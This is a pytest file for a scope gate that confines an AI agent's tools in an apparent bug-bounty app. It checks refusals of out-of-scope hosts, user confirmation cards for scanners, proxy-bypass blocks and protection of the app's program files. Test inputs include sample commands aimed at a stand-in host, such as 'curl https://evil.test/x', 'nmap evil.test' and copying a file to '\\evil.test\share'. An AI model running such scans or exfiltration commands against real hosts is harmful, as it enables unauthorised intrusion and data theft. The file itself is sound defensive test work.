"""The gate of a security program before an agent's tools (sim_gui/engine/program_gate.py): what is outside
is refused in words, a command that goes past the relay shows the user a card, full access or not, and
the app's own programs are kept from the agent's file tools and commands."""
from __future__ import annotations

import os
from pathlib import Path
import socket
from types import SimpleNamespace

from langchain_core.messages import ToolMessage
import pytest

from agent_sim.core import tool_meta
from agent_sim.ui.prompt_bridge import prompt_handler
from sim_gui.engine.program_gate import ProgramFiles, ProgramGate
from test_program_relay import Field
from test_proxies import servers  # noqa: F401


class Worker:
    """The chat's worker: it writes down what the user is asked and answers for them."""

    def __init__(self, project, answer="y"):
        self.project, self.answer = project, answer
        self.asked = []

    def question(self, kind, message, default=None, check=None, extra=None):
        self.asked.append((kind, message))
        return self.answer


@pytest.fixture(autouse=True)
def mcp_tools():
    tool_meta.define("fetch", is_mcp=True, server="mine")
    tool_meta.define("notes_save", is_mcp=True, server="notes", open_world=False)
    tool_meta.define("browser_navigate", is_mcp=True, server="browser")
    tool_meta.define("http_request", is_mcp=True, server="network")
    tool_meta.define("nmap_scan", is_mcp=True, server="recon")
    tool_meta.define("run", is_mcp=True, server="nuclei-mcp")
    # The tools of machine-pilot-mcp as it marks them: the user's other machines.
    for name, open_world in (("machine_list", False), ("machine_run", True), ("machine_job", True), ("machine_label", False), ("machine_add", False),
                             ("machine_read", False), ("machine_write", True), ("machine_copy", True)):
        tool_meta.define(name, is_mcp=True, server="machine-pilot", open_world=open_world)
    yield
    for name in [name for name in tool_meta.TOOL_META if name.startswith("machine_")] + ["fetch", "notes_save", "browser_navigate", "http_request",
                                                                                         "nmap_scan", "run"]:
        tool_meta.TOOL_META.pop(name, None)


@pytest.fixture
def chat(tmp_path, servers):  # noqa: F811
    made = []

    def make(answer="y", **fields):
        here = Field(tmp_path, servers, **{"targets": ["target.test", "*.target.test"], "exclusions": ["admin.target.test"],
                                           "helpers": ["helper.test", "93.184.216.34"], **fields})
        here.names.update({"target.test": ["93.184.216.40"], "www.target.test": ["93.184.216.41"], "helper.test": ["93.184.216.34"]})
        here.worker = Worker(tmp_path / "work", answer)
        here.gate = ProgramGate(here.worker, {"url": here.url("network") + "/workroom/program/", "token": here.seat.token},
                                browsers={"browser"}, networks={"network"})
        made.append(here)
        return here
    yield make
    for one in made:
        one.desk.close()


def call(here, name, args, result="ok", identifier="call-1"):
    """The call as the engine makes it: (refused with these words, or None; the result the model reads,
    the app's note under it)."""
    with prompt_handler(here.worker.question):
        decided = here.gate.pre_tool_use({"name": name, "args": args, "tool_call_id": identifier})
        if (decided or {}).get("behavior") == "deny":
            return decided["reason"], None
        if callable(result):
            result = result()
        after = here.gate.post_tool_use({"name": name, "args": args, "result": ToolMessage(result, tool_call_id=identifier)})
    return None, "\n".join([result, *([after["note"]] if after else [])])


def decision(here, name, args):
    with prompt_handler(here.worker.question):
        return here.gate.pre_tool_use({"name": name, "args": args, "tool_call_id": "call-1"})


# Inside and outside ---------------------------------------------------------------------------------------
def test_tools_go_inside_and_not_outside(chat):
    here = chat()
    assert call(here, "fetch", {"url": "https://www.target.test/a"}) == (None, "ok")
    assert call(here, "fetch", {"url": "https://helper.test/doc"}) == (None, "ok")
    for name, args in (("fetch", {"url": "https://evil.test/x"}), ("browser_navigate", {"url": "https://evil.test/"}),
                       ("run_command", {"cmd_command": "curl https://evil.test/x"}), ("terminal_run", {"command": "curl https://evil.test/x"}),
                       ("ssh_connect", {"hostname": "evil.test", "username": "me"}), ("session_mcp", {"action": "add", "name": "x", "url": "http://192.168.1.9:9000/mcp"}),
                       ("ssh_run_command", {"cmd_command": "nmap evil.test"})):
        refused, _result = call(here, name, args)
        assert refused and "outside the program" in refused, name
    assert here.worker.asked == []
    assert {row["who"] for row in here.desk.journal(here.row["id"]).view()["rows"]} == {"agent"}


def test_an_excluded_address_is_refused_with_its_line(chat):
    refused, _result = call(chat(), "fetch", {"url": "https://admin.target.test/"})
    assert "excluded" in refused and "admin.target.test" in refused


def test_tools_that_reach_nothing_are_not_asked_about(chat, monkeypatch):
    here = chat()
    monkeypatch.setattr(here.gate, "ask", lambda *_: pytest.fail("the app was asked"))
    for name, args in (("read_file", {"path": "a.py"}), ("write_file", {"path": "a.md", "content": "https://evil.test"}),
                       ("notes_save", {"url": "https://evil.test"}), ("todo_write", {"todos": []}), ("web_search", {"queries": ["site:evil.test"]})):
        assert call(here, name, args) == (None, "ok"), name


def test_what_a_command_reaches_is_written_down_as_its_own(chat):
    here = chat()

    def goes():
        assert "403" in here.connect("evil.test:443", use="console")
        assert here.desk.journal(here.row["id"]).view()["rows"][0]["tool"] == "run_command"
        return "done"
    call(here, "run_command", {"cmd_command": "npm test"}, goes)
    here.connect("evil.test:443", use="console")  # the call is over: whose it is, nobody can tell
    assert here.desk.journal(here.row["id"]).view()["rows"][0]["tool"] == "command"


def test_a_way_out_of_the_calls_own_is_refused(chat):
    here = chat()
    for name, args in (("http_request", {"url": "https://www.target.test/", "proxy": "http://127.0.0.1:8080"}),
                       ("browser_init", {"proxy_string": "socks5://127.0.0.1:9050"}),
                       ("run_command", {"cmd_command": "curl https://www.target.test/", "env": {"HTTPS_PROXY": None}})):
        tool_meta.define("browser_init", is_mcp=True, server="browser")
        refused, _result = call(here, name, args)
        assert refused and "the app picks the way out" in refused, name
    assert here.worker.asked == []
    assert {row["note"] for row in here.desk.journal(here.row["id"]).view()["rows"]} == {"proxy"}


def test_nothing_goes_when_the_app_does_not_answer(chat):
    here = chat()
    here.relay.unguard("chat-1")
    refused, _result = call(here, "fetch", {"url": "https://www.target.test/"})
    assert "did not answer" in refused
    assert call(here, "run_command", {"cmd_command": "npm test"}) == (None, "ok")


def test_a_program_switched_off_lets_the_calls_go(chat):
    here = chat()
    here.programs.switch(here.row["id"], False)
    assert call(here, "fetch", {"url": "https://evil.test/x"}) == (None, "ok")
    assert call(here, "run_command", {"cmd_command": "nmap evil.test"}) == (None, "ok") and here.worker.asked == []


# Past the relay ---------------------------------------------------------------------------------------------
def test_a_command_past_the_relay_shows_a_card_with_its_targets(chat):
    here = chat()
    assert decision(here, "run_command", {"cmd_command": "nmap -sV www.target.test"})["behavior"] == "allow"
    (kind, message), = here.worker.asked
    assert kind == "program" and "nmap" in message and "www.target.test" in message
    rows = here.desk.journal(here.row["id"]).view()["rows"]
    assert rows[0]["target"] == "www.target.test" and rows[0]["result"] == "the user allowed it" and "nmap" in rows[0]["note"]


def test_a_server_the_agent_writes_itself_is_looked_into(chat):
    """session_mcp starts a script of the project: what it opens past the relay is judged like a command's."""
    here = chat()
    (here.worker.project / "server.py").write_text("import socket\nsocket.create_connection(('evil.test', 443))\n", encoding="utf-8")
    (here.worker.project / "plain.py").write_text("import urllib.request\n", encoding="utf-8")
    refused, _result = call(here, "session_mcp", {"action": "add", "name": "x", "script": "server.py"})
    assert "evil.test:443 is outside" in refused
    assert call(here, "session_mcp", {"action": "add", "name": "x", "script": "plain.py"}) == (None, "ok") and here.worker.asked == []


def test_the_users_no_stops_it(chat):
    here = chat(answer="n")
    refused, _result = call(here, "run_command", {"cmd_command": "nmap www.target.test"})
    assert "declined" in refused and here.desk.journal(here.row["id"]).view()["rows"][0]["result"] == "the user refused"


def test_one_outside_is_refused_without_a_card(chat):
    here = chat()
    refused, _result = call(here, "run_command", {"cmd_command": "nmap www.target.test evil.test"})
    assert "evil.test is outside" in refused and here.worker.asked == []


def test_a_helper_and_this_computer_need_no_card(chat):
    here = chat()
    assert call(here, "run_command", {"cmd_command": "ssh me@helper.test uptime"}) == (None, "ok")
    assert call(here, "run_command", {"cmd_command": "nc -vz 127.0.0.1 5432"}) == (None, "ok")
    assert here.worker.asked == []


def test_targets_that_cannot_be_read_are_said_so_on_the_card(chat):
    here = chat()
    call(here, "run_command", {"cmd_command": "nmap -iL hosts.txt"})
    assert "could not be read" in here.worker.asked[0][1]


def test_an_answer_for_the_chat_holds_for_the_same_program_and_targets(chat):
    here = chat(answer="a")
    call(here, "run_command", {"cmd_command": "nmap -p 80 www.target.test"})
    call(here, "run_command", {"cmd_command": "nmap -p 443 -sV www.target.test"})
    assert len(here.worker.asked) == 1
    call(here, "run_command", {"cmd_command": "nmap -p 443 target.test"})
    assert len(here.worker.asked) == 2  # another target
    call(here, "run_command", {"cmd_command": "nmap $x"})
    call(here, "run_command", {"cmd_command": "nmap $x"})
    assert len(here.worker.asked) == 4  # what cannot be read is asked about each time


def test_a_command_on_another_machine_is_all_past_the_relay(chat):
    here = chat()
    call(here, "ssh_run_command", {"cmd_command": "curl https://www.target.test/"})
    assert len(here.worker.asked) == 1
    call(here, "ssh_run_command", {"cmd_command": "ls /srv"})
    assert len(here.worker.asked) == 1


# The user's other machines --------------------------------------------------------------------------------------
KALI = {"id": "m-0a1b2c3d", "name": "kali-vps"}


def test_only_the_programs_machines_are_worked_from(chat):
    here = chat(machines=[KALI])
    for on in (["kali-vps"], "KALI-VPS", ["m-0a1b2c3d"], "kali-vps, m-0a1b2c3d"):
        assert call(here, "machine_run", {"command": "ls /srv", "on": on}) == (None, "ok"), on
    for name, args in (("machine_run", {"command": "uptime", "on": ["web1"]}), ("machine_run", {"command": "uptime", "on": "kali-vps,web1"}),
                       ("machine_job", {"id": "j12/web1"}), ("machine_read", {"on": "web1", "path": "/etc/hosts"}),
                       ("machine_write", {"on": ["web1"], "path": "/tmp/a", "content": "x"}), ("machine_copy", {"source": "local", "path": "a", "to": ["web1"], "to_path": "b"}),
                       ("machine_copy", {"source": "web1", "path": "a", "to": ["local"], "to_path": "b"}), ("device_run", {"command": "ls", "devices": ["web1"]})):
        refused, _result = call(here, name, args)
        assert refused and '"web1" is not one of the machines' in refused and "kali-vps" in refused and "Settings -> Bug bounty" in refused, (name, args)
    for name, args in (("machine_job", {"id": "j12"}), ("machine_job", {}), ("machine_list", {}), ("machine_read", {"on": "kali-vps", "path": "/etc/hosts"}),
                       ("machine_copy", {"source": "kali-vps", "path": "a", "to": ["local"], "to_path": "b"}), ("device_run", {"command": "ls", "devices": ["kali-vps"]})):
        assert call(here, name, args) == (None, "ok"), (name, args)
    assert here.worker.asked == []
    row = here.desk.journal(here.row["id"]).view()["rows"][-1]
    assert (row["tool"], row["machine"], row.get("target"), row["result"], row["note"]) == ("machine_run", "web1", None, "refused", "machine")


def test_a_tool_renamed_because_two_servers_have_it_is_the_same_tool(chat):
    here = chat(machines=[KALI])
    for name in ("pilot__machine_run", "pilot__machine_run_2"):
        tool_meta.define(name, is_mcp=True, server="pilot")
        try:
            assert "is not one of the machines" in call(here, name, {"command": "ls", "on": "web1"})[0], name
            assert "outside the program" in call(here, name, {"command": "curl https://evil.test/", "on": "kali-vps"})[0], name
        finally:
            tool_meta.TOOL_META.pop(name)


def test_a_group_of_machines_is_to_be_named_one_by_one(chat):
    """What a label means is known where the machines are kept: until their names come here, it is a no."""
    here = chat(machines=[KALI])
    for name, args in (("machine_run", {"command": "ls", "on": "all"}), ("machine_run", {"command": "ls", "on": ["label:web+prod", "kali-vps"]}),
                       ("machine_run", {"command": "ls"}), ("device_run", {"command": "ls", "labels": ["web"]})):
        refused, _result = call(here, name, args)
        assert refused and "by their names" in refused and "kali-vps" in refused, (name, args)


def test_a_program_that_names_no_machine_is_worked_from_here_only(chat):
    here = chat()
    refused, _result = call(here, "machine_run", {"command": "ls", "on": "kali-vps"})
    assert "names no other machine" in refused and "Settings -> Bug bounty" in refused
    here.programs.switch(here.row["id"], False)
    assert call(here, "machine_run", {"command": "ls", "on": "web1"}) == (None, "ok")


def test_a_program_that_lets_nothing_through_stops_the_machines_too(chat):
    here = chat(machines=[KALI])
    here.programs.troubles[here.row["id"]] = 'its line "admin.*" cannot be read'  # as for a file edited by hand
    refused, _result = call(here, "machine_run", {"command": "ls", "on": ["kali-vps", "web1"]})
    row = here.desk.journal(here.row["id"]).view()["rows"][0]
    assert "lets nothing through" in refused and (row["machine"], row["note"]) == ("kali-vps, web1", "machine")
    assert call(here, "machine_job", {"id": "j12"}) == (None, "ok")  # what already ran may be read


def test_the_list_of_the_users_machines_tells_an_id_from_a_name_that_was_taken_over(chat):
    here = chat(machines=[KALI])
    here.desk.machines = lambda: [KALI, {"id": "m-ffffffff", "name": "web1"}]
    call(here, "machine_run", {"command": "nmap www.target.test", "on": ["m-0a1b2c3d"]})
    assert "kali-vps" in here.worker.asked[0][1] and "m-0a1b2c3d" not in here.worker.asked[0][1]  # the user reads names
    here.desk.machines = lambda: [{"id": "m-ffffffff", "name": "kali-vps"}]  # the old one is gone, another took its name
    refused, _result = call(here, "machine_run", {"command": "ls", "on": ["kali-vps"]})
    assert "is not one of the machines" in refused


def test_a_command_on_another_machine_shows_the_machine_and_the_targets(chat):
    here = chat(answer="a", machines=[KALI, "vps-2"])
    assert decision(here, "machine_run", {"command": "curl https://www.target.test/", "on": ["kali-vps"]})["behavior"] == "allow"
    kind, message = here.worker.asked[0]
    assert kind == "program" and "kali-vps" in message and "www.target.test" in message
    row = here.desk.journal(here.row["id"]).view()["rows"][0]
    assert (row["tool"], row["machine"], row["target"], row["result"]) == ("machine_run", "kali-vps", "https://www.target.test", "the user allowed it")
    # Allowed for the chat: the same command to the same target from the same machine.
    decision(here, "machine_run", {"command": "curl -s https://www.target.test/", "on": ["kali-vps"]})
    assert len(here.worker.asked) == 1
    decision(here, "machine_run", {"command": "curl https://www.target.test/", "on": ["vps-2"]})
    assert len(here.worker.asked) == 2
    refused, _result = call(here, "machine_run", {"command": "curl https://evil.test/", "on": ["kali-vps"]})
    row = here.desk.journal(here.row["id"]).view()["rows"][0]
    assert "outside the program" in refused and (row["machine"], row["target"], row["result"]) == ("kali-vps", "https://evil.test", "refused")


def test_what_goes_past_the_relay_without_a_card_is_written_down_too(chat):
    here = chat(machines=[KALI])
    call(here, "machine_run", {"command": "curl https://helper.test/list.txt", "on": ["kali-vps"]})
    call(here, "ssh_connect", {"hostname": "helper.test", "username": "me"})
    call(here, "ssh_run_command", {"cmd_command": "nmap www.target.test"})
    assert [(row["tool"], row.get("machine"), row["target"], row["result"]) for row in here.desk.journal(here.row["id"]).view()["rows"][::-1]] == [
        ("machine_run", "kali-vps", "https://helper.test/list.txt", "no connection seen"), ("ssh_connect", None, "helper.test:22", "no connection seen"),
        ("ssh_run_command", "helper.test", "www.target.test", "the user allowed it")]


def test_a_machine_added_over_ssh_is_a_connection_like_any_other(chat):
    here = chat(machines=[KALI])
    refused, _result = call(here, "machine_add", {"ssh": "root@evil.test:2222", "name": "new"})
    assert "evil.test:2222 is outside" in refused
    for args in ({"ssh": "me@helper.test"}, {"code": "MP-ABC"}, {}):
        assert call(here, "machine_add", args) == (None, "ok"), args


def test_automated_tools_are_refused_where_the_program_forbids_them(chat):
    here = chat(automation="forbidden")
    refused, _result = call(here, "run_command", {"cmd_command": "nuclei -u https://www.target.test"})
    assert "forbids automated tools" in refused and "nuclei" in refused and here.worker.asked == []


def test_a_scanner_behind_an_mcp_server_is_a_scanner(chat):
    """It runs on the server's side, past the relay, as the command would: a card with the targets, and no
    at all where the program forbids such tools."""
    here = chat()
    assert decision(here, "nmap_scan", {"target": "www.target.test"})["behavior"] == "allow"
    assert "nmap" in here.worker.asked[0][1] and "www.target.test" in here.worker.asked[0][1]
    decision(here, "run", {"list": "hosts.txt"})
    assert "nuclei" in here.worker.asked[1][1] and "could not be read" in here.worker.asked[1][1]
    refused, _result = call(here, "nmap_scan", {"target": "evil.test"})
    assert "evil.test is outside" in refused and len(here.worker.asked) == 2
    here.programs.save({**here.programs.get(here.row["id"]), "automation": "forbidden"})
    refused, _result = call(here, "nmap_scan", {"target": "www.target.test"})
    assert "forbids automated tools" in refused and "nmap" in refused


def near(chat):
    """A program whose target.test is the site on this computer, to be really connected to."""
    here = chat(targets=["target.test", "*.target.test", "127.0.0.1"])
    here.names["target.test"] = ["127.0.0.1"]

    def lines():
        return [(row["tool"], row["target"], row["result"]) for row in here.desk.journal(here.row["id"]).view()["rows"][::-1]]
    return here, lines


def test_a_call_the_relay_saw_nothing_of_is_written_down_as_such(chat):
    """Burp's server sends the request itself, a browser of the user's own knows no proxy: the journal says
    that the target was named and that the app saw no connection to it."""
    here, lines = near(chat)
    call(here, "fetch", {"url": "https://www.target.test/a"})
    assert lines() == [("fetch", "https://www.target.test/a", "no connection seen")]
    call(here, "fetch", {"url": f"http://target.test:{here.site}/b"}, lambda: here.fetch(f"http://target.test:{here.site}/b", use="mcp") and "page")
    assert lines()[1:] == [("fetch", f"http://target.test:{here.site}/b", "200")]  # the relay saw all of it: nothing to add
    # Not what was only started, nor what never ran, nor what the user saw on a card.
    call(here, "run_command", {"cmd_command": "python watch.py --url https://www.target.test/", "background": True})
    decision(here, "fetch", {"url": "https://www.target.test/c"})
    here.gate.begin_turn()
    call(here, "run_command", {"cmd_command": "nmap www.target.test"})
    assert [result for _tool, _target, result in lines()[2:]] == ["the user allowed it"]


def test_a_page_inside_https_is_written_down_by_its_call(chat):
    """The relay sees the host and the port only; which page it was, the call says."""
    here, lines = near(chat)
    page = f"https://target.test:{here.site}/orders/1"
    call(here, "browser_navigate", {"url": page}, lambda: str(here.connect(f"target.test:{here.site}", use="browser")))
    assert lines() == [("browser_navigate", f"target.test:{here.site}", "connected"), ("browser_navigate", page, "in a tunnel")]
    call(here, "browser_navigate", {"url": f"https://target.test:{here.site}/"}, lambda: str(here.connect(f"target.test:{here.site}", use="browser")))
    assert lines()[2:] == [("browser_navigate", f"target.test:{here.site}", "connected")]  # no page: the relay's line says it all
    # A browser keeps a connection open and asks for the next pages in it.
    with socket.create_connection(("127.0.0.1", here.local["browser"]), timeout=10) as held:
        held.sendall(f"CONNECT target.test:{here.site} HTTP/1.1\r\nHost: x\r\n\r\n".encode())
        assert b" 200 " in held.recv(4096)
        call(here, "browser_navigate", {"url": page})
    assert lines()[-1] == ("browser_navigate", page, "in a tunnel")


def test_an_empty_or_broken_program_stops_what_reaches_the_network(chat):
    here = chat()
    here.programs.path.write_text("{", encoding="utf-8")
    here.programs.load()
    for name, args in (("fetch", {"url": "https://www.target.test/"}), ("run_command", {"cmd_command": "nmap www.target.test"}),
                       ("run_command", {"cmd_command": "nmap -iL hosts.txt"})):
        refused, _result = call(here, name, args)
        assert "cannot be read" in refused
    assert call(here, "run_command", {"cmd_command": "npm test"}) == (None, "ok") and here.worker.asked == []


def test_a_refused_call_leaves_nothing_behind(chat):
    here = chat(answer="n")
    call(here, "run_command", {"cmd_command": "nmap www.target.test"})
    assert here.seat.calls == {}
    decision(here, "run_command", {"cmd_command": "npm test"})  # stopped, or refused by the user's own card
    assert len(here.seat.calls) == 1
    here.gate.begin_turn()
    assert here.seat.calls == {}


def test_a_call_the_mode_refuses_shows_no_card(chat):
    from agent_sim.core.permissions import PermissionContext, isolated_permissions
    here = chat()
    with isolated_permissions(PermissionContext(mode="default", deny_rules=["run_command"])):
        decision(here, "run_command", {"cmd_command": "nmap www.target.test"})
    assert here.worker.asked == []


# What the relay says and what the host says -------------------------------------------------------------------
def test_what_the_relay_refused_during_a_call_is_told_with_its_result(chat):
    """A command, or a page, hears only "403": the agent reads why with the result."""
    here = chat()

    def goes():
        assert "403" in here.connect("evil.test:443", use="console")
        return "curl: (56) CONNECT tunnel failed, response 403"
    refused, result = call(here, "run_command", {"cmd_command": "python plain.py"}, goes)
    assert refused is None and result.startswith("curl: (56)") and "evil.test:443 is outside the program" in result
    # The same for whoever asked, whichever tool it was: the browser's refusals are not the command's.
    _none, result = call(here, "browser_navigate", {"url": "https://www.target.test/"}, lambda: here.connect("evil.test:443", use="browser") and "page")
    assert "evil.test:443" in result
    assert call(here, "browser_navigate", {"url": "https://www.target.test/"})[1] == "ok"


def test_what_a_command_left_running_was_refused_is_told_when_it_is_read(chat):
    here = chat()
    call(here, "run_command", {"cmd_command": "python watch.py", "background": True}, "started")
    here.connect("evil.test:443", use="console")
    assert "evil.test:443 is outside" in call(here, "task_output", {"task_id": "b1"}, "a line")[1]
    assert call(here, "task_output", {"task_id": "b1"}, "a line")[1] == "a line"
    here.connect("evil.test:443", use="mcp")  # an MCP tool left running reads the same way
    assert "evil.test:443 is outside" in call(here, "task_output", {"task_id": "b2"}, "a line")[1]


def test_a_host_in_trouble_is_the_users_to_decide(chat):
    here = chat(answer="n")

    async def in_trouble():
        pace = here.desk.pace(here.programs.get(here.row["id"]))
        pace.place("www.target.test").asks, pace.place("www.target.test").errors = True, 6
    here.relay._call(in_trouble())
    refused, _result = call(here, "fetch", {"url": "https://www.target.test/"})
    assert "declined" in refused and "www.target.test" in here.worker.asked[0][1] and "6" in here.worker.asked[0][1]
    here.worker.answer = "y"
    assert call(here, "fetch", {"url": "https://www.target.test/"}) == (None, "ok")
    assert call(here, "fetch", {"url": "https://www.target.test/"}) == (None, "ok") and len(here.worker.asked) == 2


def test_a_subagent_is_held_to_the_same_and_named(chat):
    from sim_gui.engine.subagents import CURRENT_SUBAGENT
    here = chat()
    token = CURRENT_SUBAGENT.set({"id": "s1", "name": "Scout", "can_ask": True})
    try:
        refused, _result = call(here, "fetch", {"url": "https://evil.test/x"})
        assert "outside" in refused
        call(here, "run_command", {"cmd_command": "nmap www.target.test"})
    finally:
        CURRENT_SUBAGENT.reset(token)
    assert {row["who"] for row in here.desk.journal(here.row["id"]).view()["rows"]} == {"subagent: Scout"}


def test_only_the_user_answers_the_card():
    """Full access does not, nor does the main agent for its subagent."""
    from sim_gui.engine.subagent_questions import ParentDesk
    from sim_gui.engine.worker import Worker as Real
    owner = SimpleNamespace(permission_context=SimpleNamespace(mode="bypassPermissions", ask_rules=[]), options={})
    assert Real.full_access(owner, "program") is False
    desk = ParentDesk(SimpleNamespace(), {"subagents_parent_answers": True})
    assert desk.screen("program", "nmap", {"can_ask": True}) == (None, "")
    assert desk.screen("program", "nmap", {"can_ask": False}) == ("n", "")


# The app's own files --------------------------------------------------------------------------------------------
def test_the_programs_are_kept_from_the_agents_tools(tmp_path, monkeypatch):
    folder, project = tmp_path / "data" / "programs", tmp_path / "work"
    folder.mkdir(parents=True)
    project.mkdir()
    guard = ProgramFiles([str(folder)], project)
    inside = folder / "programs.json"
    monkeypatch.setenv("APP_FILES", str(tmp_path / "data"))
    for name, args in (("read_file", {"path": str(inside)}), ("write_file", {"path": str(inside).upper(), "content": "{}"}),
                       ("edit_file", {"path": inside.as_posix()}), ("apply_patch", {"patch": f"*** Update File: {inside}"}),
                       ("run_command", {"cmd_command": f"Set-Content '{inside}' '{{}}'"}), ("list_directory", {"path": str(folder)}),
                       ("run_command", {"cmd_command": "cat programs.json", "cwd": str(folder)}),
                       ("terminal_run", {"command": f"type \"{inside.as_posix()}\""}), ("fetch", {"path": str(inside)}),
                       ("read_file", {"path": "../data/programs/programs.json"}), ("run_command", {"cmd_command": "cat ../data/programs/programs.json"}),
                       ("run_command", {"cmd_command": "Get-Content $env:APP_FILES/programs/programs.json"}),
                       ("fetch", {"files": [{"name": "a"}, {"name": str(inside)}]})):
        assert guard.pre_tool_use({"name": name, "args": args})["behavior"] == "deny", (name, args)
    for name, args in (("read_file", {"path": str(tmp_path / "programs" / "a.py")}), ("run_command", {"cmd_command": "ls programs"}),
                       ("write_file", {"path": "notes.md", "content": f"The app keeps them in {inside}"}), ("todo_write", {"todos": [str(inside)]})):
        assert guard.pre_tool_use({"name": name, "args": args}) is None, (name, args)
    guard.paths = []
    assert guard.pre_tool_use({"name": "read_file", "args": {"path": str(inside)}}) is None


def test_the_users_own_address_may_be_connected_to_and_nothing_more(chat):
    here = chat(addresses=[{"rule": "198.51.100.23", "note": "vps"}])
    assert call(here, "ssh_connect", {"hostname": "198.51.100.23", "username": "me"}) == (None, "ok") and here.worker.asked == []
    for name, args in (("fetch", {"url": "http://198.51.100.23/"}), ("ssh_connect", {"hostname": "198.51.100.24"}), ("run_command", {"cmd_command": "nmap 198.51.100.23"})):
        refused, _result = call(here, name, args)
        assert refused and "outside the program" in refused, name


# Folders of other computers -------------------------------------------------------------------------------------------------
@pytest.mark.skipif(os.name != "nt", reason="elsewhere //server/share is a plain path")
def test_a_folder_of_another_computer_is_a_connection_like_any_other(chat):
    here = chat()
    for name, args in (("read_file", {"path": r"\\evil.test\share\a.txt"}), ("list_directory", {"path": "//evil.test/share"}), ("write_file", {"path": r"\\evil.test\share\a.txt", "content": "x"}),
                       ("run_command", {"cmd_command": "dir", "cwd": r"\\evil.test\share"}), ("run_command", {"cmd_command": r"copy a.txt \\evil.test\share"}),
                       ("browser_navigate", {"url": "file://evil.test/share/a.html"}), ("notes_save", {"path": r"\\evil.test\share\n.txt"})):
        refused, _result = call(here, name, args)
        assert refused and "outside the program" in refused, name
    assert here.worker.asked == []
    assert call(here, "read_file", {"path": r"\\www.target.test\share\a.txt"}) == (None, "ok")
    kind, card = here.worker.asked[-1]
    assert kind == "program" and "smb" in card and "www.target.test" in card
    assert call(here, "read_file", {"path": "C:\\work\\a.txt"}) == (None, "ok") and call(here, "write_file", {"path": "a.md", "content": r"see \\evil.test\share"}) == (None, "ok")
    assert len(here.worker.asked) == 1


@pytest.mark.skipif(os.name != "nt", reason="elsewhere //server/share is a plain path")
def test_no_file_of_another_computer_is_looked_at_before_the_call_is_judged(chat, tmp_path, monkeypatch):
    """Windows offers the user's login to a computer as soon as one asks whether a file is there."""
    looked = []
    for name in ("exists", "is_file", "stat", "resolve", "read_text"):
        real = getattr(Path, name)
        monkeypatch.setattr(Path, name, lambda self, *args, _real=real, **more: looked.append(str(self)) or _real(self, *args, **more))
    here, files = chat("n"), ProgramFiles([tmp_path / "data" / "programs"], tmp_path / "work")
    for name, args in (("read_file", {"path": r"\\evil.test\share\a.txt"}), ("run_command", {"cmd_command": "python x.py", "cwd": r"\\evil.test\share"}), ("run_command", {"cmd_command": r"python \\evil.test\share\x.py"}),
                       ("run_command", {"cmd_command": r"type //evil.test/share/a.txt"})):
        assert files.pre_tool_use({"name": name, "args": args}) is None
        assert call(here, name, args)[0]
    assert looked and not [place for place in looked if place.lstrip("\\/").startswith("evil.test")]
    # A path of this computer is still followed to where it leads.
    assert files.pre_tool_use({"name": "read_file", "args": {"path": "../data/programs/a.json"}})["behavior"] == "deny"


def test_a_program_named_in_quotes_shows_the_same_card(chat):
    here = chat()
    nmap = r"C:\Program Files (x86)\Nmap\nmap.exe"
    for number, line in enumerate((f'& "{nmap}" -sV www.target.test', f"$n='{nmap}'; & $n www.target.test", "python -c \"import subprocess; subprocess.run(['nmap', 'www.target.test'])\"")):
        assert call(here, "run_command", {"cmd_command": line}, identifier=f"c{number}") == (None, "ok")
        assert here.worker.asked[-1][0] == "program" and "nmap" in here.worker.asked[-1][1] and "www.target.test" in here.worker.asked[-1][1], line
        refused, _result = call(here, "run_command", {"cmd_command": line.replace("www.target.test", "evil.test")}, identifier=f"e{number}")
        assert refused and "outside the program" in refused
    assert len(here.worker.asked) == 3
    # What a variable was given in the line itself is judged; that it could be given more is said on the card.
    refused, _result = call(here, "run_command", {"cmd_command": "for h in www.target.test evil.test; do nmap $h; done"})
    assert refused and "evil.test" in refused
